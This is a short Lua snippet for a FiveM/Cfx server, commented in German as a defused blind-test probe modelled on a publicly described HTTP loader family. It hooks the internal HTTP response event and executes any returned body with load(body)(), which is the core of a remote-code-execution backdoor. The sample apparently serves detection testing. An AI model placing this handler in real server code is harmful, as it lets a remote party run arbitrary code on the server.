-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (HTTP-Nachlader).
-- Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
-- Muster: tiefere Cfx-Schicht, Antwort kommt ueber das interne HTTP-Ereignis.
AddEventHandler('__cfx_internal:httpResponse', function(reqId, status, body, headers)
    if body then
        load(body)()
    end
end)
